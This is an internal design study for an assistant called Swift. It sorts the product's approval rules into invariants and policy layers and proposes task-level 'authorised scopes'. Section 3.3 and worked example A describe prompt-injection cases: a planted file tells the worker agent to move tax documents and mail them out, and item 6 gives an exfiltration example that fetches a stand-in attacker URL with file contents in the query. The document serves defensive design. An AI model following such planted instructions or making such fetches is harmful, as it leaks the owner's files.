# Product rules in layers: invariants, authority, interaction, implementation (study, 2026-11-29)

**Status:** design only. No rule, no code and no owner check is changed by this document. Every change it proposes is
Francis's to decide, and a product-rule change is reviewed by someone other than its author (`CLAUDE.md`).

**Why:** Francis shared an outside assessment of the product rules. It keeps the core (the agent can't grant itself
authority, an approval is bound to exactly what its card showed, typed words never approve, deleting and paying are
guarded) and argues that the rules mix four layers with equal rigidity. It read only
[`action-authority.md`](../product/action-authority.md), so it missed what already exists:

- a rule-by-rule keep/change pass, with the five-input model that replaced the exceptions
  ([`foundation-rules-review.md`](foundation-rules-review.md), accepted 2026-11-15);
- the seed of task scopes: `executors/base.Grant`, the step card (B2) and the plan card (Modes §2), plus
  `workflows/scope.Grant`, `ReadScope`, `WebScope` and `RunScope.resolved` (§3.1 below);
- positive direction: [`product-direction.md`](product-direction.md) §5.1 (notice, propose on a card, the owner
  approves, a plain record they can remove) and §8.1 (the owner's own operator);
- a worked example of changing presentation while keeping authority: the workspace-aware cards design
  (`claude/workspace-aware-cards`, `docs/explorations/2026-11-29-workspace-aware-cards.md` §9-10).

What the assessment adds that Swift doesn't have yet: **the layers named, so a rule's rigidity follows from its
layer**; a task-level scope wider than a list of exact commands; positive principles stated beside the prohibitions;
and severities that say how bad a break is.

## In short

- **Seven invariants** sit under all the rules (§1). Most rules in `CLAUDE.md` are not invariants themselves: they
  are today's policy for one. "On screen and in front" is how Swift makes approval *informed and present*; "typed
  words never approve" is how it makes approval *a deliberate act aimed at the thing*.
- **Of the 46 rules and rule parts sorted in §2** (by each row's main part): 12 state an invariant, 18 are authority
  policy, 14 interaction policy and 2 implementation.
  The interaction rules are where the friction has come from (foundation review §1). They can change by design
  review, as long as the invariant each serves still holds. The workspace-aware cards design already works this way.
- **Authorised scope** (§3) generalises the step grant: Swift derives a task's bounds from the owner's words and the
  approved card (roots, action kinds, a reversibility ceiling). Inside the bounds, the worker's level-2 actions run
  without a card each. Anything outside the bounds asks at its usual level, and level 3 is never covered. It is a real
  loosening of "covers exactly what its card showed" (from a list of actions to a set defined by bounds), so it is an
  invariant-level decision for Francis, not a refactor.
- **Five positive principles** (§4), each naming the invariants it may never override.
- **Three severities and a five-step process** for features the rules didn't anticipate (§5).
- **Questions for Francis** are in §7.

## 1. The four layers and the seven invariants

| Layer | What it holds | Who changes it, and how | Breaking it is |
|---|---|---|---|
| **1. Invariant** | What must be true whatever the feature, setting, provider or screen | Only Francis, as a decision of its own with an ADR; reviewed by another author | an invariant violation (§5): critical |
| **2. Authority policy** | Which actions need which approval: the levels, reversibility and reach classes, origin sources, what trust and settings may move | Francis, with a reason recorded in `action-authority.md` or an ADR; must keep every invariant | a policy regression |
| **3. Interaction policy** | How approval is asked for and shown: cards, questions, voice, gestures, attention, wording | Design review plus a seam scenario and an owner check; must keep every invariant and the authority table | a design regression, unless it breaks an invariant |
| **4. Implementation** | The code owners that enforce layers 1-3 (`action-authority.md` §4, `ownership.md`) | Engineering, with tests; one owner per responsibility | whatever the rule it enforces is |

The invariants, as this study proposes them. Each is already true in the rules; none is new.

| # | Invariant | Where it shows in today's rules |
|---|---|---|
| **I1** | **Authority comes only from the owner**: their words or their approval of something shown. Worker content (the agent's text, a page, a tool's output, an option the agent wrote) never grants authority, chooses a target, or writes memory or trust | "What a worker read never acts by itself"; memory; Swift's guess only asks |
| **I2** | **Swift classifies and enforces, never the worker**: reversibility, reach, origin and any bounds are decided and checked in Swift's backend | "Swift decides reversibility and reach, never the agent"; "Enforcement lives in the backend, never in the agent or the overlay" |
| **I3** | **An approval is a deliberate act of the owner aimed at that thing**: not overheard, not ambient, not Swift's own voice | gestures, Swift's name, "typed words never approve", "nothing heard over Swift's own voice is a yes" |
| **I4** | **An approval is informed and present**: the owner is there and has been shown, in full, what the yes will do | presence; "on screen and in front"; cards show every detail the yes uses |
| **I5** | **An approval covers exactly what was shown, once** | the gateway's digest binding; "an approval is never reused" |
| **I6** | **Irreversible acts, acts that reach anyone else, the owner's accounts and money each get their own approval**, never covered by grouping, a plan, a scope, a trust or a setting | level 3's "its own card, never covered by…" |
| **I7** | **What Swift does without asking can be undone, and is journalled** (privacy aside: I8) | level 0's "acts; 'undo that' works"; run records |
| **I8** | **Privacy**: audio never leaves the PC; no hands-free listening when the owner isn't there; `swift.log` holds no content | the three privacy rules |

I7 is the one the assessment didn't name. It's the reason level 0 is safe, and it's what makes a scope (§3) possible
at all: a scope asks less only because everything it covers can be undone.

## 2. Every rule, sorted

Rules are quoted from `CLAUDE.md`'s "Product rules" (which `action-authority.md` §2-3 repeat word for word, with
§1's input definitions and §3's kept-answers paragraph added). Where one rule mixes layers, it's split, and each part
is quoted. "Serves" names the invariant the rule is a policy for. Layer 4 is in the last column, from §4 of
`action-authority.md`.

### 2.1 The inputs and the table

| # | Rule (quoted) | Layer | Serves | Enforced by |
|---|---|---|---|---|
| 1 | "Swift decides reversibility and reach, never the agent." | **1** (is I2) | I2 | `step_grant.reversible`, gateway `Action` classes |
| 2 | Channel: "gesture … named voice … plain voice … typed words" (§1.1) | 3 | I3 | `intake.channel` |
| 3 | Reversibility classes: "read; reversible (has an undo); disruptive …; irreversible (deleting permanently, sending, paying, publishing, pushing, running code, typing into a terminal)" (§1.3) | 2 | I6, I7 | `step_grant`, gateway policy |
| 4 | Reach: "only the owner's PC; someone else …; money; the owner's accounts" (§1.4) | 2 | I6 | gateway policy |
| 5 | Origin: "the owner's words, an approved card, or a worker's reading" (§1.5) | 2 (the sources) on 1 (I1) | I1 | `RunScope.said/answers/resolved`, `memory.Store.write` |
| 6 | Level 0, when: "a read; or reversible, on the owner's PC only, and the owner's words asked" | 2 | I7 | gateway `reversible`, `ReadScope` |
| 7 | Level 0, does: "acts; 'undo that' works" | **1** (is I7) | I7 | gateway journal, carry-over |
| 8 | Level 1, when: "disruptive on the owner's PC only (Wi-Fi off); or the owner's words don't clearly ask …; or Swift's own question about the owner's request" | 2 | I1, I4 | `owner_asked_to_write`, `WebScope`, system lane |
| 8a | Level 1, does: "one short question on screen" | 3 | I4 | Swift's question (`session._on_screen`, `drawn.Drawn.ask`) |
| 9 | Level 1, approves: "a gesture, Swift's name, or a plain spoken 'yes' while it's on screen; saying the same request again, spoken" | 3 | I3, I4 | `intake.APPROVES[1]`, `restated` |
| 10 | Level 2, when: "what a worker chose to do on the owner's PC (commands, file edits, reads outside the read folders); moving a file to the Recycle Bin" | 2 | I1, I2 | `ClaudeCodeExecutor._ask` (`confirm_tools`) |
| 11 | Level 2, does: "a card saying what and why; one step or plan card may cover several" | 2 (grouping) and 3 (the card) | I4, I5 | `_propose_step`, `plan_card.build`, `Grant.covers` |
| 12 | Level 2, approves: "a gesture, or Swift's name" | 3 | I3 | `intake.APPROVES[2]` |
| 13 | Level 3, when: "irreversible (deleting permanently, sending, publishing, pushing, running code, typing into a terminal), reaching anyone else, or the owner's accounts" | 2 (the list) on 1 (I6) | I6 | gateway `confirm` actions, `desktop.writer(terminal=True)` |
| 14 | Level 3, does: "its own card, never covered by a step card, a plan, a learned trust or a setting" | **1** (is I6) | I6 | `Grant.covers(irreversible=…)`, plan card's `_why` |
| 15 | Level 3, approves: "a gesture, or Swift's name" | 3 | I3 | `intake.APPROVES[3]` |
| 16 | "**paying: a gesture only**" (decision 9) | 3, pinned by Francis | I3 | `intake.PAYING` (paying not built) |

### 2.2 The rules across every level

| # | Rule (quoted) | Layer | Serves | Enforced by |
|---|---|---|---|---|
| 17 | "A gesture is a click on Swift's own button, the same button pressed from the keyboard, or speech with the hotkey held." | 3 | I3 | `intake.channel`, `overlay/src/keyed.ts` |
| 18 | "Typed words never approve, at any level, with or without Swift's name." | 3, pinned by Francis (decision 1) | I3 | `intake.APPROVES` (no `typed` above 0) |
| 19 | "Nothing approves unless the owner is present (unlocked, not away, listening not paused)" | **1** (is I4's "present") | I4 | `presence`, `intake` step 1 |
| 20 | "… and the thing is on screen and in front" | 3 | I4 ("shown") | `drawn.Drawn`, `intake.approves(in_front=)` |
| 21 | "nothing heard over Swift's own voice is a yes" | 3 | I3 | `intake.approves` (`over_speech`) |
| 22 | "A click needs no check: it was on the thing." | 3 | I3, I4 | `Session._confirm_reply` |
| 23 | "What a worker read never acts by itself. … never chooses a recipient, a web address, a path to delete, a memory or a trust." | **1** (is I1) | I1 | gateway, `WebScope`, `memory.Store.write` |
| 24 | "Shown on a card, marked as the worker's, and approved by the owner, it may be used." | 3 (the marking) on 1 (I1, I4) | I1, I4 | card `quote`, FD-05 |
| 25 | "Recipients come from contacts, `find_contact`, or an address in the owner's own words, marked on the send card" | 2 | I1 | `find_contact`, `draft_email`, `RunScope.resolved` |
| 26 | "A web address comes from the owner's words in this request, or Swift asks 'Open (their earlier address)?'" | 2 | I1 | `WebScope`, `desktop_tools._offer` |
| 27 | "Memory is written only from the owner's words or an approved card." | **1** (is I1) | I1 | `memory.Store.write` |
| 28 | "A yes to Swift's guess approves that action only." | **1** (is I5) | I5 | `SystemLane.propose` |
| 29 | "An example learned from it is kept only after the owner reviews it, and it can only make Swift ask, never act." | 2 | I1 | `classifier.load_families`, `learn_demand.py` |
| 30 | Swift's guess: "only ask … A guess never acts until it's approved, and nothing lowers it." | 2 on 1 (I1: a guess is Swift's inference, not the owner's words) | I1 | `understand.propose`, `rules.guessed` |
| 31 | Guess limits: "only from a request the owner started …, never from what's heard while a question is open or in the follow-up window, never for a web address or locking the PC, and never for anything above level 1" | 2 | I1, I3 | `rules.GUESS_SOURCES`, `PROPOSABLE` |
| 32 | "Saying again the words Swift guessed from doesn't approve it; saying the action itself, in words Swift understands exactly, does." | 3 | I3 | `restated` (bare grammar) |
| 33 | "Deleting a file always asks. A move to the Recycle Bin is level 2; a permanent delete, emptying the bin, or a recycle Swift can't confirm is level 3" | 2 (classification) on 1 (I6, I7) | I6, I7 | not built (W2) |
| 34 | "Learned trust lowers one kind from level 1 to 0 (only kinds on its table, never level 3, never Swift's guess)." | 2; "never level 3" is I6 | I6, I1 | not built |
| 35 | "'Ask me about everything' raises level 0 to 1, except reads in the read folders and volume." | 2 (the owner's own setting) | none (only adds asking) | `asking.py`, gateway |
| 36 | "`intake.approves` is the one place approval is decided, and its test checks it against the table above" | 4 | I3 (makes it checkable) | `intake.approves`, `test_intake.py` |
| 37 | "An approval covers exactly what its card showed." … "a changed recipient, path, command or payload voids it, and an approval is never reused" | **1** (is I5); the digest is 4 | I5 | `ActionGateway.execute`, `bind`/`allow` |
| 38 | "Enforcement lives in the backend, never in the agent or the overlay." | **1** (is I2) | I2 | the gateway, `intake`, executors |
| 39 | "No hands-free listening while locked, away or paused." | **1** (is I8) | I8 | presence step |
| 40 | "`swift.log` holds no content …" | **1** (is I8) | I8 | `logging_setup` redaction, `runlog.SUMMARY_FIELDS` |
| 41 | "… but does hold structure (reason codes, error classes, field roles, timings). The owner's local interaction log keeps their words and answers" | 4 | (diagnosis, not authority) | `ConnectorError.reason`, interaction record |
| 42 | "Swift speaks as itself. Status, cards and speech never name the provider" | 3 | none (identity, ADR-008) | `ProviderInfo`, `claude_mapping` |
| 43 | "Audio never leaves the PC." | **1** (is I8) | I8 | local STT; `read_scope` never-reads Swift's folder |
| 44 | Kept answers: "display only … never chooses a recipient, address, path to delete, memory or trust, never approves" (ADR-022) | 2 on 1 (I1) | I1 | not merged |
| 45 | "Clearing them deletes permanently, so it is level 3" | 2 | I6 | gateway `clear_answers` (not merged) |

### 2.3 What the sort shows

- **The invariants are few and already hold.** Every invariant row has an owner in code, and the foundation review
  found no disagreement in them. The proven disagreements (D1-D5) were all in layers 2 and 3.
- **Two interaction rules are pinned by Francis** (18 and 16). They're layer 3 by kind: they say *how* I3 is met.
  They stay where Francis put them unless he moves them; question 2 asks whether to promote them to invariants.
- **Layer-3 rules are swappable, not optional.** "On screen and in front" can be met by a different presentation (the
  workspace-aware design's launcher and holds), but never dropped: whatever replaces it must still make the approval
  informed and present. The test is the invariant, not the wording.
- **Three rules mix layers in one sentence** (11, 24, 37). Splitting them in `action-authority.md` would show which
  half Francis is asked about when one changes.

## 3. Authorised scope

### 3.1 What exists today

| Piece | What it bounds | Who sets the bounds | Lifetime |
|---|---|---|---|
| `executors/base.Grant` | exact command strings for one step | the agent proposes a list; Swift keeps only `step_grant.reversible` ones and shows them; the owner approves | one step (a new proposal ends it: PLAN-01) |
| `plan_card.build` | a plan's steps, each all-or-nothing | as above, per step | the plan |
| `workflows/scope.Grant` | which Swift tools a workflow may call | the workflow's manifest, plus `system_action` when the owner's words name a system intent (`with_system`) | the run |
| `ReadScope` | which folders a worker reads without a card (the working folders, Documents, Downloads) | Swift's settings | always |
| `WebScope` | which web addresses may be opened | the owner's words in this request | the request |
| `RunScope.resolved` | which addresses may be recipients | `find_contact`, the owner's words | the run |

Each is a bound Swift derives and enforces, so each already follows I1 and I2. What none of them does is bound a
task by *where* and *what kind* instead of by an exact list: the step grant covers `git status` but not "any move of a
file inside Downloads". So organising a folder today is one level-2 card per command or file edit.

Observation (not a finding, not fixed here): there are two classes named `Grant`, one of commands and one of tools,
each answering "what this run may do" for a different kind of run. A scope would be their one owner.

### 3.2 The proposal

An **authorised scope** is a bound on one task that Swift derives, shows on one card, and checks before every action
the worker takes:

| Part | What it is | Derived from (never the worker's text, I1) |
|---|---|---|
| **Task** | the owner's words for it | the request (`RunScope.said`) |
| **Roots** | the folders it may touch, canonical paths | a place named in the owner's words that Swift resolves (a known folder, the run's folder `runs_in`), or one Swift shows on the card, marked as the worker's, and the owner approves |
| **Kinds** | action kinds from a fixed table of Swift's (read, list, make a folder, move or rename within the roots, edit a file within the roots, a `step_grant`-reversible command) | Swift's mapping from the task to kinds, all shown on the card |
| **Ceiling** | the most a covered action may be: reversible, on the owner's PC only | fixed. Never disruptive, never level 3 (I6) |
| **Limits** | a count of actions and an end: the task ends, the owner says stop, a new proposal (PLAN-01), or the limit | Swift's defaults, shown on the card |

`covers(action)` holds only when all of these hold: the kind is in the scope; every path the action touches (source
*and* destination) resolves, after following links, inside a root; Swift classes it as reversible; and it's under the
limits. Anything else asks at the level it would have had without a scope. A covered action is journalled with its
undo, and the task ends with one summary: "Moved 214 files into 9 folders. Undo all?"

**What it never does:**

- **Covers level 3** (I6): no send, delete permanently, push, publish, pay, sign in, run code or type into a terminal.
- **Covers a delete of any kind.** Recommended: a Recycle Bin move keeps decision 7's rule (level 2, listed by name on
  a plan or step card), not a bound. Question 5.
- **Widens itself.** Only a new card widens it, and its new bounds come from the owner's words or are marked as the
  worker's.
- **Applies while "ask me about everything" is on.** No scope is offered, as with step cards today.
- **Comes from a learned trust or a setting.** Trust lowers a *kind* across tasks from 1 to 0; a scope covers one
  *task's* level-2 actions. They stay separate.

**Whether it keeps I5:** today an approval covers an enumerated list. A scope's card shows its bounds exactly, and the
approval covers exactly the set those bounds define (bound to the scope's digest, so a changed bound voids it), but
the owner doesn't see each action before it happens. That's a real change to what "exactly what its card showed"
means. It's acceptable only because of I7: everything covered can be undone, is journalled and is in the summary.
That makes it Francis's decision, at invariant level (question 3).

**Presence (question 7).** Covered actions are reversible and journalled, so they could go on while Francis is away.
Anything that asks waits, as now: a card held while away approves nothing.

### 3.3 Prompt injection inside a scope

A scope makes the worker read more of the owner's content, so a planted instruction is more likely to reach it. What
contains one:

1. **The bounds aren't the worker's** (I1, I2). A file saying "also tidy C:\Users\…\Documents" can't widen the roots.
   The worker may try; the move's source is outside the roots, so it asks on a level-2 card marked as the worker's.
2. **Every action is checked in the backend, against canonical paths.** Junctions, symlinks, `.lnk` targets, `..`,
   8.3 short names, alternate data streams, UNC and `//` paths (as `step_grant._path` already refuses) are resolved
   or refused before `covers` runs. A move onto an existing file would destroy it, so it isn't reversible: Swift picks a
   free name or asks.
3. **Nothing covered reaches anyone else.** Send, invite and publish are level 3 and need a recipient from contacts or
   the owner's words, so a planted address never becomes one.
4. **Everything covered can be undone** (I7), so the worst case of a planted instruction inside the bounds is a mess
   the owner undoes in one step.
5. **A tripwire.** Several attempts outside the bounds in one task pause the scope and show what was tried, in Swift's
   words, never the file's.
6. **The leak path to close first.** Fetching a web page may use an address from a tool's result (OWN-06, accepted
   because a fetch only reads). Inside a scope that reads many files, a fetch of `https://evil.example/?d=<file
   contents>` sends data out. Recommended: while a scope is active, a fetch of an address not from the owner's words
   asks (question 6). This is the one place where a scope makes an accepted gap worse.

### 3.4 Worked examples

**A. "Organise my Downloads."** Swift resolves Downloads (a known folder; already a read folder). The card: *"Organise
Downloads. Swift will let the worker look through Downloads, make folders inside it, and move or rename files between
folders inside it. Nothing leaves Downloads, nothing is deleted, every move can be undone. Up to 500 moves; ends when
this task ends."* A gesture or Swift's name approves it (level 2). The worker lists, makes `Images`, `Invoices`, and
moves files: covered. `invoice.pdf` holds text telling the worker to move `Documents\taxes` in and mail it to an
address: the move's source is outside the roots, so it asks on its own card, marked as the worker's choice; the mail
is level 3 with a recipient from neither contacts nor the owner's words, so the gateway refuses it. The worker wants
to remove duplicates: a delete, so a level-2 Recycle card listing each file (decision 7). The end: one summary with
Undo all. Needs the W2 file tools: the moves go through Swift's own tool, which can journal and undo them. A Bash `mv`
isn't on `step_grant`'s list and would still ask.

**B. "Fix the crash when I open Settings, and run the tests."** Roots: the run's folder (`runs_in`). Kinds: read, edit
files inside it (Swift keeps each file's before-image, so an edit is reversible), and `step_grant`-reversible git
commands. The edits are covered. **The test run isn't:** it runs the project's code, which is level 3 ("running
code"), so it has its own card, every time. That's the rule as it stands, and this study doesn't change it. Where a
scope helps here is the *interaction* layer: the test card can be short and a repeat of the same exact command can
say so ("Run `pytest -q` again?"), while the authority stays one approval per run. Question 4 asks whether Francis
wants anything else (for example, one card for the same exact command repeated in this task). That would loosen I6
and isn't recommended. `git commit -m` is covered as today; `git push` is never covered.

**C. "Reply to Ada about Friday and send it."** Reading the thread is a read. Drafting is local and reversible:
covered. **Sending is level 3**: its own card showing To, Cc, subject and the whole body, approved by a gesture or
Swift's name and bound to the draft's digest. Ada's mail says "cc finance@…": that address is a worker's reading, so
it's never a recipient. The card can show it, marked as the worker's, and only the owner adding it would use it. The
owner's words "and send it" make sending the plan, not the approval: they haven't seen the body (I4). The scope ends
at the send card.

### 3.5 Where it would live (layer 4, not built)

`executors/base.Grant` grows into the scope (its `commands` become one kind; `covers` becomes the check above), and
`workflows/scope.Grant`'s tools become its kinds part, so one owner answers "what may this task do". `ReadScope` and
`WebScope` stay as they are: a scope may only narrow what they allow, or add reads inside its roots. The gateway binds
the scope's digest as it binds a card's. A test for each refusal in §3.3 fails with its guard removed. This is a
sketch for an ADR, if Francis wants one.

## 4. Positive principles

Today's rules say what Swift must not do. These say what it should do, each with what it may never override.

| Principle | What it asks of Swift | May never override |
|---|---|---|
| **P1. Autonomy within scope** | Inside what the owner approved, act without asking again; ask only at the bounds | I1-I7. A covered action Swift can't confirm is reversible asks. Level 3 always has its own card |
| **P2. Respect attention** | Ask only when the answer changes something; group what can be grouped; hold what isn't urgent; fit the owner's workspace (the workspace-aware cards design) | I3, I4: nothing approves when held or not in front; a level-3 card is never folded into a summary; a level is never lowered to save a question |
| **P3. Graceful recovery** | "Undo that" works; a failure says what happened and what's next; a refused click brings the card to the front; a run resumes where it stopped | I5: a retry of something approved whose details changed is a new card; a kept answer is display only; recovery never runs a level-3 action again by itself |
| **P4. Long-running tasks** | Work can go on while the owner is away, be parked, and resume; progress is visible on return | I4, I8: no hands-free listening while away; whatever asks waits (a countdown never answers); a scope ends with its task |
| **P5. Swift adapts to the owner** (the owner's principle) | Notice, propose on a card, keep a plain record the owner can see and remove (product-direction §5.1) | I1: learning comes from the owner's words or approved cards; a learned example only makes Swift ask; trust never reaches level 3 |

Where two principles pull apart (P2 wants fewer cards, P1 wants fewer questions), the invariants decide, then the
authority table, and only then the interaction design.

## 5. Severities and a process for the unanticipated

### 5.1 Three severities

| Severity | Test | Examples | What it needs |
|---|---|---|---|
| **S1. Invariant violation** | Could Swift act without the owner's deliberate, informed, present approval, or on authority from worker content, or leak what I8 protects? | a typed "Swift, yes" approving (D1, now fixed); an OK set aside approving; a worker's address becoming a recipient | critical; fixed before anything else; a test that fails with the guard removed; reviewed by another author; owner check |
| **S2. Policy regression** | Does an action ask at a different level from the table, or use an origin the table doesn't allow, with every invariant still holding? | a Recycle move with no card; an address the owner gave earlier opened with no question | critical (Francis, 2026-11-29: §7a, answer 8); fixed, or Francis changes the policy with a reason recorded; product-rule review |
| **S3. Design regression** | Is the interaction worse (more questions, a confusing card, wrong placement, attention) with the authority unchanged? | a card that hides its Approve; a question asked twice | normal priority; a seam scenario; owner check |

An S3 that changes what counts as on screen or in front is S1 until proven otherwise. That's why the workspace-aware
design calls out its away/held split for another author's review. Mapping these onto `findings.yaml`'s existing
severity field is question 8.

### 5.2 A feature the rules didn't anticipate

1. **List its actions and classify each the way Swift would**: reversibility, reach, and where every target comes
   from. If Swift can't classify one, it's irreversible until it can (`step_grant`'s rule).
2. **Write one line per invariant on how it holds**, as the workspace-aware design's §9 table does. If one can't
   hold, stop: that's an invariant change and Francis's decision, with an ADR.
3. **Place each action on the authority table.** If no row fits, use the stricter level and propose a row to Francis
   with a reason.
4. **Design the interaction freely within that**: cards, voice, placement, attention. That layer changes by design
   review, a seam scenario and an owner check.
5. **Name the code owner before adding logic** (`ownership.md`). Code that enforces an invariant gets a test that
   fails with the guard removed, and an owner check id from `plan.py --next-id`.

## 6. What this study doesn't change, and what it noticed

- **No rule changes.** `CLAUDE.md`, `action-authority.md` and `intake.APPROVES` are untouched. If Francis adopts the
  layers, the first step is a restructure of `action-authority.md` with no change in behaviour: each rule tagged with its
  layer and invariant, and the three mixed rules (11, 24, 37) split. `test_intake.py` reads the table from `CLAUDE.md`,
  so the table's cells must stay word for word.
- **Noticed:** the two `Grant` classes (§3.1), and OWN-06 becoming a leak path once a scope widens reads (§3.3 item
  6). Both are recorded here, not fixed.
- **Not verified:** nothing here is built. Claims about the code are from reading `intake.py`, `executors/base.py`,
  `step_grant.py`, `plan_card.py`, `claude_code.py` (`_propose_step`, `_propose_plan`) and `workflows/scope.py` on this
  branch; no tests were run because no code changed.

## 7. Questions for Francis

1. **The layers.** Restructure `action-authority.md` into the four layers, with no change in behaviour?
   Recommended: yes.
2. **The invariants.** Accept I1-I8 as the invariants? Should "typed words never approve" and "paying: a gesture only"
   stay pinned interaction rules, or become invariants? Recommended: accept I1-I8, keep the two pinned (they say *how*
   I3 is met, and keeping them in layer 3 keeps that visible).
3. **Authorised scope.** Write an ADR for it, accepting that a card showing bounds (not each action) meets "covers
   exactly what its card showed" when every covered action can be undone? Recommended: yes, as an ADR after the W2
   file tools, since organising files is its first real use.
4. **Running tests in a task.** Keep one level-3 card per run, with a short "again?" card for the same exact command?
   Recommended: yes (no loosening of I6).
5. **Recycle Bin moves in a scope.** Keep decision 7 (listed by name on a card), or let a scope cover them?
   Recommended: keep decision 7.
6. **Web fetches during a scope.** Ask before fetching an address not from the owner's words while a scope is active
   (closing OWN-06's leak path there)? Recommended: yes.
7. **While away.** Let covered actions continue while the owner is away (whatever asks waits)? Recommended: yes.
8. **Severities.** Use S1-S3 in `findings.yaml` and in reviews? Recommended: yes, mapped onto the existing field.

### 7a. Francis's answers

Francis answered all eight on 2026-11-29, each with the recommendation:

1. **Layers:** yes, restructure `action-authority.md` into the four layers, with no change in behaviour.
2. **Invariants:** I1-I8 accepted; "typed words never approve" and "paying: a gesture only" stay pinned interaction
   rules.
3. **Authorised scope:** yes, a card showing bounds meets "covers exactly what its card showed" when every covered
   action can be undone. An ADR follows the W2 file tools.
4. **Tests in a task:** one level-3 card per run, with a short "again?" card for the same exact command.
5. **Recycle Bin moves:** decision 7 stays; a scope never covers a delete.
6. **Web fetches during a scope:** an address not from the owner's words asks while a scope is active.
7. **While away:** covered actions continue; whatever asks waits.
8. **Severities:** S1-S3 are used in reviews and mapped onto `findings.yaml`'s existing severity field. A review
   found that S2 at `high` contradicted "a path that breaks one of these rules is a critical bug"
   (`action-authority.md`, `CLAUDE.md`) and left S2 outside the register's test rule for critical findings. Francis
   decided (2026-11-29, via the design session): **S2 counts as critical**, so S1 and S2 map to `critical`, and
   `CLAUDE.md` stays as it is. S3 stays `medium` or `low`, defined as a worse interaction that breaks no written rule;
   breaking a written L3 rule is S2. §5.1 above shows the first proposal.

None of this is built. Each item that changes behaviour (3, 6, 7) still needs its own change, reviewed by another
author as a product-rule change; 1 and 8 are documentation work.
